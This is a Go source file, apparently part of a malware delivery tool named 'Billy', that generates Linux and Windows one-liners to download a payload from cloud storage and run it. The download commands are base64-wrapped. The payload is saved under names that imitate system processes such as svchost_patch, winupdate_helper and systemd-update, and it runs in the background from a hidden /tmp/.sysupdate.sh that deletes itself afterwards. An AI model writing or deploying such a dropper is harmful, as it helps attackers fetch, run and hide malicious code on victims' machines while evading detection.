package scripts

import (
	"Billy/domain/storage"
	"crypto/rand"
	"fmt"
	"math/big"
	"strings"
)

var installation_script_linux = `echo "%s && chmod +x /tmp/%s && /tmp/%s"  > /tmp/.sysupdate.sh ; chmod +x /tmp/.sysupdate.sh ; /tmp/.sysupdate.sh & disown ; rm /tmp/.sysupdate.sh`
var installation_script_windows = `%s; Start-Process -Wait "$env:TEMP\%s"; Remove-Item -Path "$env:TEMP\%s"`

func GetInstallationScript(storage storage.CloudStorage, link, platform string) string {
	file := getMasqueradedName(platform)

	downloadScript := wrapWithBase64(storage.GetDownloadScript(link, platform, file), platform)
	script := fmt.Sprintf(installation_script_linux, downloadScript, file, file)

	if platform == "windows" {
		downloadScript := wrapWithBase64(storage.GetDownloadScript(link, platform, file), platform)
		script = fmt.Sprintf(installation_script_windows, downloadScript, file, file)
	}

	return runInBackgroungWithExit(script, platform)
}

func getMasqueradedName(platform string) string {
	windowsNames := []string{"svchost_patch_%d.exe", "winupdate_helper_%d.exe", "msedge_crit_%d.exe", "onedrive_fix_%d.exe", "nv_container_s_%d.exe"}
	linuxNames := []string{"systemd-update_%d", "network-daemon_%d", "cron-helper_%d", "syslog-service_%d"}

	var name string
	if platform == "windows" {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(windowsNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = windowsNames[n.Int64()]
	} else {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(len(linuxNames))))
		if err != nil {
			n = big.NewInt(1)
		}
		name = linuxNames[n.Int64()]
	}

	randNum, err := rand.Int(rand.Reader, big.NewInt(1000))
	if err != nil {
		randNum = big.NewInt(0)
	}
	return fmt.Sprintf(name, randNum)
}

func validateQuotes(script string) string {
	return strings.ReplaceAll(script, "\"", "\\\"")
}
